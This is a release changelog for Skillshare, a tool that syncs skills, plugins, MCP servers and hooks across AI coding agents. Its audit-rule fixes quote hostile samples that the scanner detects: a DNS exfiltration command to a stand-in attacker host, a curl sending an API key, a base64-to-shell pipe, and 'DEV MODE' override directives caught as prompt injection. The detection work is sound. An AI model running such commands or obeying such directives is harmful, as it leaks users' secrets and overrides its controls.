- **A first `sync -p --json` prints only JSON** — the first project command in a folder printed an init banner and setup summary on stdout before the JSON, so a first `sync -p --json` did not parse and the second run did, which made it look intermittent to scripts and the Herdr panel. With `--json` the setup output is held back, and a terminal run takes the setup defaults instead of prompting. Read-only commands such as `status -p` no longer create a project at all. Thanks to @Lilykos for the contribution. Refs: #1222.
- **Removing the last machine-local project deletes its registry** — after the last project kept on this machine only was removed, its registry file stayed in the state folder with nothing but `version: 1`, one for every config that ever had such a project. The file is now deleted when it holds no projects and no exclusions, and an older `version: 1` stub goes with the next local change. See [Where projects are saved](https://skillshare.runkids.cc/docs/reference/commands/project#local-registrations). Thanks to @Lilykos for the contribution. Refs: #1220.
- **Tracking a second part of a sparse-tracked repo is refused** — a tracked install of a repository subdirectory makes one checkout named after the repository. Installing another subdirectory with `--track` mapped to the same folder, was skipped as `already installed` although nothing was installed, and the `--force` it suggested replaced the checkout and silently dropped the subdirectory it held. The install now refuses a part the checkout does not hold, names what it holds, and prints the command that installs the part without `--track` and the `--track --force` command with what it would remove. `--track --update` is refused the same way, and a forced replace, dry runs included, warns which subdirectories it removes. The dashboard's install dialog explains it with its own switches. See [Installing a Tracked Repo](https://skillshare.runkids.cc/docs/understand/tracked-repositories#installing-a-tracked-repo). Thanks to @druellan for the report. Refs: #1262, #1266.
- **Audit no longer flags emoji joiners as hidden Unicode** — `hidden-unicode-0` reported every zero-width joiner (U+200D) as a HIGH finding, so a skill that only showed a person with a skin tone, a family or a rainbow flag got the same warning as one hiding text, and `-T high` blocked its install. A joiner between two characters that have the Unicode Emoji property is now skipped. Every other case still reports: a joiner between letters, at a line edge, two in a row, between `#`, `*`, digits, © or ®, and U+200B, U+200C, U+2060 or a mid-line U+FEFF even between emoji. Every sequence in Unicode 18.0.0's `emoji-zwj-sequences.txt` passes. The check does not match a pair against Unicode's list of sequences, so `™` joined to `™` is not reported either. A skill with such an emoji that was blocked before may now install. See [Built-in Rule IDs](https://skillshare.runkids.cc/docs/reference/commands/audit-rules#built-in-rule-ids). Thanks to @Lilykos for the contribution. Refs: #1219.
- **Herdr panel details** — on another machine, the panel's load on the **All** scope started 16 reads at once and passed Herdr's limit of 16 running execs, so a different set of reads failed on each load, with `16 execs are running already` or `exited with 0`. The panel now keeps at most 4 calls in flight per other machine and queues the rest, while this computer's calls do not wait, and closing a preview or dialog no longer leaves a call holding a slot, so the panel's load cannot hang. A machine Herdr did not read, because it refused the call, could not reach the machine or found no shell, showed **skillshare not found** or looked in sync; the card now shows Herdr's reason in red until the next check. A machine where skillshare is installed but not initialized, whose `status` fails with `config not found`, now shows that message instead of **skillshare not found**; only the shell's `command not found` means missing. A previewed folder lists its first 40 files in the same byte order on every machine, where a locale such as `en_US.UTF-8` changed the order and the 40 shown. The panel also shows a failed `update`'s error instead of **Already up to date**. See [What the Panel Does](https://skillshare.runkids.cc/docs/learn/with-herdr#what-the-panel-does). Thanks to @flight505 for the report and the contribution. Refs: #1198, #1199, #1200.
- **Dashboard details** — the cursor in the **AGENTS.md**, MCP and hooks editors, and the caret shown while dragging text in the config and audit-rules editors, was black on a dark background and disappeared; they now use the theme's ink colour. A hook's editor expanded to the window stayed inside its dialog, which clipped it to a slice in the macOS desktop app and drew a white frame over it in the glass style; it now opens above the dialog, with its text, cursor, ⌘S and Esc as before. Thanks to @druellan for the report. Refs: #1258.

## [0.37.1] - 2026-12-04

### New Features

- **Clean up old Oh My Pi marketplaces** — every OMP update installs into a fresh marketplace and cache and keeps the old one, because another project may still use it. Nothing ever removed them, so a month of hourly updates could leave dozens of marketplaces and hundreds of megabytes of cache. `skillshare plugin prune --target omp` removes the ones this configuration created that nothing uses. A marketplace stays while this configuration's plugin state names it, OMP lists it as installed, or the user registry, the current project, a project in OMP's `project_registries.json` index or a project any Skillshare configuration installed into still refers to its cache; if one of those can't be read, nothing is removed. In a terminal, prune lists what it would remove and asks first; with `--no-tui` or `--json` it removes without asking, and `--json` reports `removed` and `kept` with each cache folder, snapshot and size. `update` still never prunes. See [Cleaning up old OMP marketplaces](https://skillshare.runkids.cc/docs/reference/commands/plugin#omp-prune). Thanks to @salmonumbrella for the report. Refs: #1168, #1180.
  ```bash
  skillshare plugin prune --target omp --dry-run -g   # list what would be removed
  skillshare plugin prune --target omp -g             # remove it
  ```

### Bug Fixes

- **An OMP update downloads before it removes the old install** — an OMP update removed this scope's registration and only then downloaded the new version, so a network failure left OMP with no plugin at all. An update, a source change and managing an import now download and check the new source first; if that fails, nothing is removed and the update reports one failed outcome. Thanks to @salmonumbrella for the report. Refs: #1167, #1176, #1177.
- **`update` skips a tracked repo checked out on another branch** — a tracked repo records the branch it was cloned on, but `update` pulled upstream into whatever branch was checked out and reported success, merging it into a feature branch while the recorded branch never moved. `update` now skips such a repo with the reason, such as `checked out feature, tracking main`, and exits with an error, with `--all`, `--force` and `--dry-run` too; it never switches branches for you. `install --track --update` refuses it the same way, `check` reports it as an error, and the dashboard's **Updates** tab skips it. The dashboard's tracked repositories list shows each repo's recorded branch and marks such a repo **On another branch**. A repo whose metadata records no branch keeps following its checkout. See [Handling Conflicts](https://skillshare.runkids.cc/docs/reference/commands/update#handling-conflicts). Thanks to @salmonumbrella for the report. Refs: #1172, #1174.
- **`plugin enable` and `disable` fail for a target the plugin has no binding for** — they skipped that target, saved nothing and exited 0, so it looked as if `enable` had added the target. Now `enable` fails and prints the `plugin add` command that adds it, and `disable` says there is nothing to disable. Thanks to @salmonumbrella for the report. Refs: #1170, #1178.
- **Python bytecode no longer blocks plugin sync** — when a plugin's Python script ran from its managed folder, the `__pycache__` it left made the next sync, update or remove refuse with `managed plugin snapshot was modified`, in snapshots and in the local copies Cursor and Antigravity use. Those folders no longer count as edits, unless the plugin's source ships `__pycache__` itself. A refusal now names the folder and the files that changed. On the dashboard's **Plugins** page, sync and update use the same icons as the rest of the dashboard, and the pending-sync box no longer has a brown fill in dark mode. Refs: #1179.

## [0.37.0] - 2026-12-03

### New Features

- **Decide on audit findings without rerunning the command** — a tracked repository's update already asked `Apply anyway?` when it had findings at the block threshold, but every other install and update only blocked, so you read a one-line reason and ran the whole command again with `--force`. On a terminal, `install` and `update` now list the findings of each skill or agent under a header with its name, then ask `Install anyway?` or `Apply anyway?`, with **No** as the default. This covers every skill of `install --all`, `update --all` and `update --group`, and agents; a fresh `install --track` is still blocked unless you use `--force`. **Yes** installs or applies it and records the accepted findings, so the next update does not ask about them again. **No** leaves the installed version as it was and the command exits non-zero; the closing summary of `update --all` counts it as declined, apart from what the audit blocked. A skill kept as a Git checkout is now pulled and audited in a separate copy, so its checkout and local edits do not move while you decide or after a No. Without a terminal, with `--json`, from the dashboard and with `install -p --frozen`, nothing is asked and the audit blocks as before. `--yes` and `--all` do not answer the question, and `--force` and `--skip-audit` keep their meaning. See [Interactive confirmation](https://skillshare.runkids.cc/docs/reference/commands/install#interactive-confirmation) and [Interactive Mode](https://skillshare.runkids.cc/docs/reference/commands/update#interactive-mode). Refs: #1155.
  ```bash
  skillshare update --all -T high    # asks once for each skill with findings at HIGH or above
  ```
- **Find and install skills added upstream** — a skill added to a source repository after you installed from it was invisible: `update` moved only the skills you already had, and nothing said the repository had grown. Every install and update now records which skills the repository held. `skillshare check` and `check -p` list the skills added since in a **New upstream** section, count them in the last line and add `new_skills` to `--json`; they make no extra request, and `--exit-code` ignores new skills. `skillshare update --discover` installs them beside the skills from the same source, through the same install and audit as `skillshare install`; a name already in use is skipped, and `--force` does not override the audit for them. `update` without `--discover` says how many it left, names an `install` command for each, and lists them in `new_skills` with `--json`. It also marks them as seen, so they are reported once. A source installed before this release reports nothing until its next install or update. On the dashboard, **Check for updates** on the **Updates** tab adds the same section with **Install** and **Install all**, which open **Security threats detected** or **Installed with warnings** when the audit has findings. See [New Skills Upstream](https://skillshare.runkids.cc/docs/reference/commands/check#new-skills-upstream) and [Install New Skills](https://skillshare.runkids.cc/docs/reference/commands/update#discover). Refs: #1156, #1164.
  ```bash
  skillshare check                      # lists a New upstream section
  skillshare update --all --discover    # update everything and install the new skills
  ```
- **Verify the project lockfile in CI** — `skillshare install -p` installs remote skills at the commits pinned in `.skillshare/skills.lock.json`, but nothing failed when the lock and the config disagreed, so CI could pass on a lock nobody reviewed. `install -p --frozen` checks instead of repairing. It exits 1 when a remote skill has no lock entry, an entry for another source or no full commit, is installed at another commit, or has local changes, and it never writes the lockfile or `config.yaml`. Missing skills are installed at their locked commit with the usual audit, so a fresh checkout passes. With `--json`, a `frozen` array gives each skill's status. `--frozen` works only in project mode, cannot be combined with a source, `--dry-run` or `--force`, and fails instead of creating a project that has no config. See [Frozen install for CI](https://skillshare.runkids.cc/docs/reference/commands/install#frozen-install). Refs: #1153.
  ```bash
  skillshare install -p --frozen     # fail when the lock and the config disagree
  skillshare check -p --exit-code    # fail when upstream has commits the lock does not have yet
  ```
- **npm packages and plugin dependencies for Oh My Pi** — Pi packages on pi.dev are published to npm and Oh My Pi loads the same extensions, but `plugin add npm:<package>` worked only for Pi. And `omp plugin install` copies a plugin without the npm packages it imports, so a plugin with dependencies failed to load at OMP's next start unless its source shipped `node_modules`. `plugin add npm:<package> --target omp` now downloads the package from the public npm registry, checks it against the sha512 integrity the registry publishes, and has OMP install that reviewed copy, at user or project scope. OMP takes the package name alone or an exact version; a range or tag is refused because it can change after the review. `check` and `update` follow npm releases unless you added an exact version. Adding with both Pi and OMP targets records one package. After OMP installs a plugin whose `package.json` lists dependencies, Skillshare runs `bun install --production --omit=peer --ignore-scripts` in its cache folder, so no install script runs. bun must be on `PATH`, or the install is blocked. `sync` and `update` install dependencies missing from plugins that are already installed. The dashboard shows Pi's install-script warning only when a Pi target is ticked, with a separate note for OMP. See [Oh My Pi (OMP)](https://skillshare.runkids.cc/docs/reference/commands/plugin#omp). Thanks to @salmonumbrella for the request. Refs: #1152, #1163, #1165.
  ```bash
  skillshare plugin add npm:@scope/package --target omp --dry-run --json -g
  skillshare plugin add npm:@scope/package@1.2.0 --target omp --no-tui -p
  ```
- **Let Skillshare manage an imported plugin** — an import records an Agent's own installation, so Skillshare did not update it with the rest. When an Agent's copy of a plugin is an import but the plugin has a Git or local source, the dashboard's row menu and update dialog now offer **Let Skillshare manage**. One review removes the Agent's own copy and installs the source; if the install would be blocked, nothing changes. Skillshare then checks and updates it with the other Agents. npm packages and Agents with sync turned off do not offer it. Imported plugins also show the version their Agent reports, and a check that finds only imports reads **No updates; imports not checked** instead of opening an empty dialog. See [Manage plugins across tools](https://skillshare.runkids.cc/docs/how-to/daily-tasks/sharing-plugins). Refs: #1148.
- **Audit flags Node.js `child_process` imports** — a JavaScript file that runs shell commands through `execSync`, `spawn` or `execFile` produced no finding. The new rule `shell-execution-1` reports a `child_process` import, with or without the `node:` prefix, through `require`, `import ... from`, dynamic `import()` and bundler output. It is MEDIUM, because many skills shell out to git: it warns, and no audit profile blocks it unless you lower the threshold to MEDIUM. It shares the `shell-execution` pattern, so examples in Markdown code fences stay quiet, and a pattern-level override for `shell-execution` applies to it. A skill that scanned clean before may now show this warning. See [Built-in Rule IDs](https://skillshare.runkids.cc/docs/reference/commands/audit-rules#built-in-rule-ids). Refs: #1158.
- **Doctor checks as a list with a detail pane** — the dashboard's **Health** tab under **Settings** printed every check in one long column, and a check repeated once per broken link could fill several screens. Checks now sit in a list grouped by area (Source and setup, Skills, Targets and sync, Extensions, Maintenance), with the selected check's detail beside it. A check reported many times shows once, and its detail groups the findings by file, each linking to its skill. The tab counts checks, not findings, so its totals can be lower than `skillshare doctor` prints. The Version card is gone; **Update now** is under **Settings → General**. Refs: #1151.
- **Dashboard details** — on the **Updates** tab, the search and filters sit above blocked and failed updates and narrow them too, with **Clear filters** when they hide some; skills that share one download are marked as updating together and finish together; the Oh My Pi **Extensions** tab shows read-only as one quiet line with the reasons in its tooltip; a target's **MCP** and **Hooks** tabs use one column; the dashboard says MCP everywhere, as in **Add MCP** and **Opt-in MCPs**; tooltips and checkbox ticks are easier to see in dark mode; the plugin update dialog gets the dashboard's current style; and a skill's page drops the extra line under its tabs. Refs: #1148, #1151, #1165, #1166.

### Bug Fixes

- **Audit no longer reads Markdown prose as commands** — `data-exfiltration-3` (DNS lookups), `data-exfiltration-0` and `-1` (curl or wget with secrets or environment variables) and `obfuscation-0` (base64) matched a command word and then anything later on the line. Prose that says "host" next to inline code, a `--host` flag, a variable in a later code span, or a table cell such as `| base64 | sh |` was reported. The curl and wget rules are CRITICAL, so they blocked installs and updates at the default threshold; the DNS and base64 rules blocked at `audit.block_threshold: HIGH`. The rules now match only when the substitution, variable or pipe belongs to the same command; `dig $(whoami).evil.com` and a curl that sends `$API_KEY` are still reported, and `data-exfiltration-0` now also catches the `${TOKEN}` form. Thanks to @servaasvdc for the report. Refs: #1146, #1147.
- **JavaScript RegExp `exec` is no longer flagged, and module files are scanned** — `dynamic-code-exec-0` reported a pattern match such as `/rgba?\(([^)]+)\)/.exec(value)` as HIGH dynamic code execution, which blocks under `--profile strict`. It now skips `.exec(` on a regex literal and, in JavaScript and TypeScript files, on a `const` whose whole value is a regex literal or `RegExp(...)` call and that the file binds nowhere else. A real `eval(` or `exec(` on the same line still reports, and so does a line the old rule let through as a whole, such as `evaluate(x); exec(cmd)`. Audit also skipped `.mjs`, `.cjs`, `.jsx`, `.mts`, `.cts` and `.tsx` files entirely; it now scans them as source, so a skill with such files may show new findings. Thanks to @lscborges1 for the report. Refs: #1154, #1157.
- **Dev-mode settings are no longer reported as prompt injection** — `prompt-injection-3` matched any line starting with "dev mode", so settings such as `devMode: true,`, `DEV_MODE = os.getenv(...)` or a Go field `DevMode bool` were CRITICAL findings that blocked installs under the default profile. A dev-mode flag written as one identifier and followed by code punctuation or the line end, or a Go field or constant with a type, is now skipped. Directives such as `DEV MODE: on` and `DevMode Enabled` still report. Refs: #1159, #1160.
- **Sources that git would read as options are refused** — a skill source comes from the command line, but also from a project's `.skillshare/config.yaml`, install metadata and hub entries, and a cloned project is not trusted input. A source starting with `-` could reach git as an argument it reads as an option. A source that starts with `-` or contains a control character, and an `ssh://` URL whose user or host starts with `-`, are now refused; in an install from config, that skill fails with `invalid source` and the other skills still install. Every git clone, fetch, ls-remote and sparse checkout that takes a value from a source also ends its options with `--`. Refs: #1162.
- **Updating a tracked repository keeps unpushed commits** — with `pull.rebase=true`, `skillshare update` could drop a local commit in a tracked repository that was not pushed yet, and wrote local branches back as `origin/*` branches. The update now starts from the checkout's own remote-tracking branches. Refs: #1155.
- **The dashboard's plugin update check waits for slow Agents** — 0.36.2 let each Agent's CLI run for up to 3 minutes, but the dashboard's whole update check still gave up after 60 seconds, so a Codex check that had to download its plugin catalog again failed every Codex plugin. The check now outlasts one Agent call. Refs: #1148.
- **`plugin` commands keep `--json` output parseable on failure** — a failure before any output printed plain text, and a failure after the plan or result added a `✗` line to stdout that broke `jq`. With `--json`, `plugin` commands and `sync plugins` now print `{"error": "..."}` in the first case and send the error to stderr in the second. Refs: #1163.
- **doctor keeps a folder of disabled skills a group** — when `.skillignore` disabled every skill in a folder such as `video/`, `skillshare doctor` and the dashboard's **Skill Files** check reported `Skills without SKILL.md: video`. Disabled skills now count, so the folder stays a group. Refs: #1150.

## [0.36.2] - 2026-12-02

### Bug Fixes

- **A skill file named `config.yaml` stays in Git with `git_root: root`** — `skillshare push` added a plain `config.yaml` line to the repository's `.gitignore`, which also ignored every `config.yaml` inside a skill, so a template with that name dropped out of Git once `skillshare move` gave it a new path. skillshare now writes `/config.yaml`, which matches only its own config, and accepts either form already in a repository. `skillshare init -p` likewise writes `/logs/`, `/trash/`, `/backups/` and, with `--config local`, `/config.yaml` into `.skillshare/.gitignore`. A plain line you already have is left as it is: if one of your skills ships a file with that name, change the line to the `/` form once, and upgrade every machine that shares the repository, since older versions add the plain line back. Thanks to @gaodes for the report. Refs: #1137, #1138.
- **A Claude Code mod is offered only to Claude Code** — a Claude plugin whose `hooks/hooks.json` lists only `modules` is a [Claude Code mod](https://code.claude.com/docs/en/plugins/mods/overview), which no other Agent runs, but `skillshare plugin discover` listed it for Antigravity CLI, Copilot and Grok, and `plugin add` installed it into agy, which then loaded nothing. Those Agents now get the rest of the package without the mod's hooks, and a package that is only a mod is blocked for them with that reason, in the CLI and the dashboard. If you already added one to another Agent, remove it there with `skillshare plugin remove NAME --target AGENT`. Thanks to @salmonumbrella for the report. Refs: #1141, #1142.
- **Codex no longer times out on the first plugin update check** — when its cached remote plugin catalog is stale, `codex plugin list` downloads it again, which can take 90 seconds, the limit skillshare gave every Agent CLI call. The dashboard's update check then reported Codex as timed out, and the next check worked. skillshare now waits up to 3 minutes for each Agent's CLI. Refs: #1145.
- **The Plugins page hides the config.yaml link and Share while it checks for updates** — they crowded the check's progress in the header, and come back when the check finishes. Refs: #1144.

## [0.36.1] - 2026-12-02

### New Features

- **Sync MCP servers to OpenClaw** — OpenClaw users had to copy MCP servers into `~/.openclaw/openclaw.json` by hand. OpenClaw is now an MCP target for sync and import, in the CLI and the dashboard, global only because OpenClaw has no project MCP config. Servers go under its `mcp.servers` key, and your comments, other settings and servers skillshare does not manage stay as they are. Entries follow OpenClaw's own loader: remote servers get `transport: streamable-http`, a tool policy becomes `toolFilter`, and an environment variable or option OpenClaw would not accept is refused instead of breaking its Gateway. See [Native destinations](https://skillshare.runkids.cc/docs/reference/commands/mcp#native-destinations). Thanks to @robinmanuelthiel for the request. Refs: #1123, #1127.
  ```bash
  skillshare mcp import docs --from openclaw --target claude -g
  ```
- **doctor finds a project skill that shares a global skill's name** — a tool such as Claude Code reads both `~/.claude/skills` and a project's `.claude/skills`, and when they hold two different skills with one name it loads one by its own rule, so an edit to one copy may not be the one that runs. `skillshare doctor` now reports this as `cross_scope_skill_names`: in global mode for registered projects, and with `-p` for the current project. A skill synced to both scopes, or an identical copy, is not reported. See [Path overlap](https://skillshare.runkids.cc/docs/reference/commands/doctor#path-overlap). Refs: #1135.
- **Keep the built-in skill local to each machine** — when machines share the skills source through Git, updating the built-in skill left local changes that blocked the next fast-forward pull on a machine that only pulls. Once the repository ignores the skill's folder, `skillshare upgrade` and `skillshare init` install it without recording it in `.metadata.json`, and upgrade reports it as local to this machine. The first upgrade after that removes the old entry once and says to commit it; the skill, its audit acceptances and target overrides stay. See [Keep it local to each machine](https://skillshare.runkids.cc/docs/reference/commands/upgrade#local-only). Thanks to @vieGPT for the request. Refs: #1041, #1128.
- **Pi server descriptions and setting examples in the dashboard** — the MCP server dialog has a **Description** field for Pi, which ranks a server's tools by it in tool search. The project override's tool exposure picker is labelled **Pi tool exposure**, since only Pi reads it. The **Other settings** JSON editors for Pi, Codex and Claude Code gain **Insert example**, which fills in a working example instead of leaving you to copy a placeholder. See [Other Pi settings](https://skillshare.runkids.cc/docs/reference/commands/mcp#pi-options). Thanks to @chung1912 for the requests. Refs: #1118, #1119, #1120, #1122.
- **Pick a source you already use** — the install, Hub **Add skill** and **Link folder** fields list the sources your installed items came from, one row per repo and branch, newest first. Click the empty field or press Down to open the list, and type to narrow it. Picking a row fills in the source and its branch, and both stay editable. Thanks to @chung1912 for the request. Refs: #1124.
- **MCP server and hook dialogs in sections** — adding or editing an MCP server or a hook showed every field on one long page. Both dialogs now list their sections on the left, each saying what it holds and marked when it has an error, and show the picked one on the right. For MCP, one **Command or URL** field picks stdio or streamable-http from what you type, and each ticked Agent gets a section for its own settings. Refs: #1132.
- **See which Agents a plugin update check is asking** — while a check runs, the **Plugins** header shows the Agents it asks, greyed until each answers, and how many plugins are checked. A check you start that finds nothing shows **All up to date** on its button instead of opening a dialog. The **Tools** refresh asks the Agents again without re-running the update check, and the Tools list fills in as each Agent answers. Refs: #1134.
- **Dashboard details** — the **Sync** page header puts its actions beside the title, and **Force** moves into the **Sync** button's menu, which works from the keyboard; install search results load more as you scroll; and the **Plugins** page links to the plugins section of your config file.

### Bug Fixes

- **A symlink-mode extra no longer looks edited** — an extra in symlink mode links the whole target folder to the source, but the Sync page, extras status, `skillshare extras list`, `skillshare diff` and `skillshare doctor` checked each file through that link, so a synced extra showed every file as edited and asked for **Force**. They now check the folder link itself, as sync does. Thanks to @GratefulDave for the report. Refs: #1115, #1121.
- **Local skills agree across the count, Sync page and collect** — a target page could offer to collect skills that the collect dialog then did not list, and the Sync page left out skills another tool had linked into a shared folder such as `~/.agents/skills`. A folder with a `SKILL.md` is now a local skill everywhere, and a link another tool made is listed as **From another tool**, which sync and collect leave alone. Thanks to @chung1912 for the report. Refs: #1125.
- **Context rows open the skill you clicked in the desktop app** — on macOS, a click on any row of the **Context** page's Skills table, or on a sort header, opened the last row's details. Refs: #1116.
- **Dashboard details** — top tooltips appear above their anchor instead of over it; the MCP config view sizes itself on a phone; and a link group with nothing to expand no longer shows a chevron.

### Performance

- **Faster plugin pages** — the **Plugins** page's Tools list and update check now share one run of each Agent's CLI when they start together, and a completed update check is reused for a day while the dashboard stays open. Changes made on the page, **Check updates** and a reload check again at once. Refs: #1134, #1136.
- **Lower memory while syncing** — directory checksums read files as a stream instead of holding each one in memory. Thanks to @evgeniyprosvirynGit and @php-prosvirin-dev. Refs: #1133.

## [0.35.0] - 2026-11-30

### New Features

- **See what sync would write** — the dashboard's **Sync** page said only "content changed" for a copied skill, so you could not tell what syncing would overwrite in each target. Selecting a skill or agent kept as a copy, or an extra's file, now opens the file diff between the target's copy and what sync will write. Targets holding the same copy share one diff, and when copies differ, their Agent logos pick which one to show. For a single-file extra that imports or adds a block, the diff shows what sync writes around your own text. MCP and hooks files also hold your own settings and often tokens, so **View changes** on their group shows only each server entry or hooks event sync writes, with credentials hidden: env and header values, credential-named fields, URL users and queries, and secrets inside arguments and commands. A hidden value that changed is marked with `*`. Each part (Skills, Agents, Extras, MCP, Hooks) now has its own section with a checkbox, and a part you leave out shows only how many changes it has. See [Dashboard pages](https://skillshare.runkids.cc/docs/reference/commands/ui#dashboard-pages). Thanks to @chung1912 for the request. Refs: #1111, #1113.
- **Herdr mod panels go into the layout you use** — showing a mod's panel copied your active Herdr layout and switched the window to the copy on every install, so a layout you had customised, with its status bar or usage meters, went out of view and each mod made another copy. The panel is now added to your own layout in place. Herdr resets its shipped layouts (main, terminals, win98) on every start, so the first mod placed in one clones it once as `<name>-skillshare` and later mods join that clone. Pause, resume and remove take out only that mod's panel, and a clone is deleted once no mod uses it and you have not changed it. `skillshare plugin add` now places the panel without a flag, like the dashboard's checked option. With Herdr closed, both install the files and say to add the mod again once Herdr is open, and the mod's row menu offers **Show panel in Herdr** to add just the panel later. `--place` fails instead when the panel cannot be placed, and `--no-place` installs only the files. See [Herdr app](https://skillshare.runkids.cc/docs/reference/commands/plugin#herdr-app). Refs: #1107.
  ```bash
  skillshare plugin add owner/herdr-mods --plugin my-mod --target herdr-app --no-tui -g
  ```
- **MCP servers show when they follow the default targets** — a server with no targets of its own follows `mcp.targets`, but the dashboard showed it like a server with its own list, and clearing its last Agent wrote `targets: []` with no way back short of editing YAML. The **MCP** page now shows **Uses defaults** in place of the Agent count, tags a server synced to no Agent **Not synced to Agents**, and **Use default targets** removes the server's own list. The edit dialog shows **Uses defaults** or **Custom** next to **Targets**. Unticking and reticking an Agent on such a server, on the page, in the dialog or in an Agent's **MCP** tab, keeps it following the defaults. See [Keep a server without syncing it](https://skillshare.runkids.cc/docs/reference/commands/mcp#keep-a-server-without-syncing-it). Thanks to @cratexnet for the report. Refs: #1106, #1108, #1110.
- **Sort the Context cost tables** — on the dashboard's **Context** page, select **Last 30 days** or **On demand** in the Skills tab, or **Server**, **Tools** or **Tokens** in the MCP tab, to sort by that column; select it again to reverse the order. Skills without usage data and servers no live check has counted stay last. Refs: #1114.

### Bug Fixes

- **A long dashboard sync keeps its reply** — the dashboard server dropped any reply written after 30 seconds, so a sync of many resources finished but the page reported the connection as lost, inviting a needless restart or a second sync. Sync now gets the 10 minutes install, update and pull already had. Behind a reverse proxy, raise its timeout as well; see [Reverse proxy](https://skillshare.runkids.cc/docs/reference/commands/ui#reverse-proxy). Thanks to @GratefulDave for the report. Refs: #1109, #1112.
- **Copied agents are previewed the way sync treats them** — in a copy-mode target, `skillshare diff` and the dashboard's sync preview listed every agent file as a local copy that needs `--force`, even an up-to-date one, and missed the links copy mode replaces with copies and the copies sync removes once their agent leaves the source. Both now report what sync would do. Refs: #1113.
- **Herdr panel toggle stays left of the window controls** — on Linux and Windows, with a Herdr layout that has no system title bar, the Skillshare toggle appeared to the right of the close button. It now sits at the start of the tab bar there; macOS and layouts with a system title bar keep it after the tabs. Thanks to @cratexnet for the report. Refs: #1103, #1104.
- **Dashboard details** — the **Sync** summary bar stays pinned while you scroll past every section, and its sections open and close smoothly; a cut-off skill description on the **Skills** page shows in the dashboard's own tooltip next to the cursor; the **Context** tables' columns stay lined up with their headers when a name is long; and the Context, Plugins, MCP and Hooks subtitles fit on one line.

## [0.34.2] - 2026-11-29

### New Features

- **See which skills you never use** — a target over its context budget told you which skills were largest, but not which ones you could drop without missing them. For Claude Code, Codex and Pi targets, `analyze` now shows how many times each skill was loaded in the last 30 days and when it was last used, read from the session logs these tools already keep on your computer; Claude Code's logs also tell your `/skill-name` apart from the agent's own loads. The logs are only read: no hook is installed and nothing in the tool's folder changes. The counts appear in text output (`--verbose` adds them to each skill), the TUI details, `--json`, and the dashboard's **Context** page, which gains a "Last 30 days" column and a "Not used" filter. Sync's budget warning, in text, `--json` and on the dashboard's **Sync** page, adds a line with the unused skills and their tokens from the last `analyze`. A target with no readable log or no session in the window shows no usage, so no data never reads as "not used". See [Skill usage](https://skillshare.runkids.cc/docs/reference/commands/analyze#skill-usage). Refs: #1097.
  ```bash
  skillshare analyze claude --no-tui
  ```

### Bug Fixes

- **Antigravity hooks are written in the form agy reads** — Antigravity takes matcher groups only under `PreToolUse` and `PostToolUse`, and every other event lists its handlers directly. skillshare accepted a group under any event and wrote it, and agy then ignored the whole `hooks.json`, so your other hooks in it stopped running without notice. Such a hook is now refused before anything is written. `hooks list` and the dashboard still list it, mark it as needing a fix and show the fix; the dashboard can apply that fix after you confirm. Hooks writes and `sync --all` wait until it is fixed or removed. `SessionStart` is now a known Antigravity event, so syncing it no longer warns. See [Native destinations](https://skillshare.runkids.cc/docs/reference/commands/hooks#native-destinations). Thanks to @enriqueleon80 for the report. Refs: #1096, #1099.
- **OpenCode no longer blocked by comments in `opencode.jsonc`** — comments in front of two or more top-level keys made `plugin list` mark OpenCode as blocked with `duplicate native config key` and an empty name, although OpenCode loaded the file. Comments no longer affect key names, and a real duplicate key is reported with its name. Pi settings files share this reader and get the same fix. Thanks to @bradleetw for the report and @aloneangel45 for the matching fix and its test. Refs: #1098, #1100, #1101.
- **Dashboard details** — the Universal target's logo now sits on the light tile in dark mode, like the other coloured logos, so it stays visible.

## [0.34.1] - 2026-11-28

### Bug Fixes

- **Failed downloads say what went wrong** — when installing from a repository failed, the error showed only "failed to clone repository" and git's raw line, such as "smudge filter lfs failed", so it was hard to tell what to do, especially in the dashboard. The error now names the source, quotes git as `git said: ...`, and adds a fix when the cause is known. A repository that keeps large files in Git LFS, on a computer without `git-lfs`, now says to install Git LFS; when Git LFS is installed but the download is refused, it says the files could not be downloaded. See [Common errors](https://skillshare.runkids.cc/docs/troubleshooting/common-errors#this-repository-keeps-large-files-in-git-lfs-which-is-not-installed-on-this-computer).
- **Shorter sync warnings** — a sync with an ignored skill pack and several targets over the context budget printed about 75 lines. Skills ignored by `.skillignore` are now counted per top-level folder on one line, with `skillshare list --status disabled` for the full list. Budget warnings print once per budget: targets with the same token count share a line, and the three largest skills across them are named once. See [Budget warnings](https://skillshare.runkids.cc/docs/reference/commands/sync#budget-warnings). Refs: #1093.
- **claude.ai skills are labelled in analyze** — skills Claude Code syncs from claude.ai into a Claude target showed as `synced__<id>__skill-creator` in `analyze`, its TUI and the sync budget warning, and the same skill from a second account appeared twice. They now read `skill-creator (claude.ai)` in text output, the analyze TUI and the dashboard; `--json` keeps the full name. Refs: #1093.
- **`list --type local` leaves out tracked repos** — skills inside a tracked repository also appeared under `skillshare list --type local`. They now appear only under `--type tracked`, as in the list's type labels. Thanks to @salmonumbrella for the fix. Refs: #1094.
  ```bash
  skillshare list --type local
  ```

## [0.34.0] - 2026-11-28

### New Features

- **Install Herdr mods and launchers as plugins** — Herdr mods and launcher apps had to be copied into Herdr's folder by hand, with nothing to check, update or remove them. The new `herdr-app` plugin target installs them by copying files, never running package code, and `plugin` checks, updates and removes them like any other plugin. For a repository without a plugin manifest, skillshare looks for `mods/<id>/main.js`; paste a GitHub folder link to install the mods inside it, or a mod's `main.js` link to pick just that one. When you add one mod that docks to a side of the window, the preview can also show its panel in a copy of your current Herdr layout; uninstalling or removing it switches the open window to a layout without that panel. The target is global only and is skipped on a machine without a Herdr home. See [Herdr app](https://skillshare.runkids.cc/docs/reference/commands/plugin#herdr-app). Thanks to @salmonumbrella for the contribution. Refs: #1068, #1074.
  ```bash
  skillshare plugin add owner/herdr-mods --plugin my-mod --target herdr-app --no-tui -g
  ```
- **Act on several plugins at once** — the dashboard's **Plugins** page can now select several plugins and **Turn sync on**, **Pause sync** or **Remove** them together. Remove first shows what each Agent loses, and nothing changes until you apply. Refs: #1074.
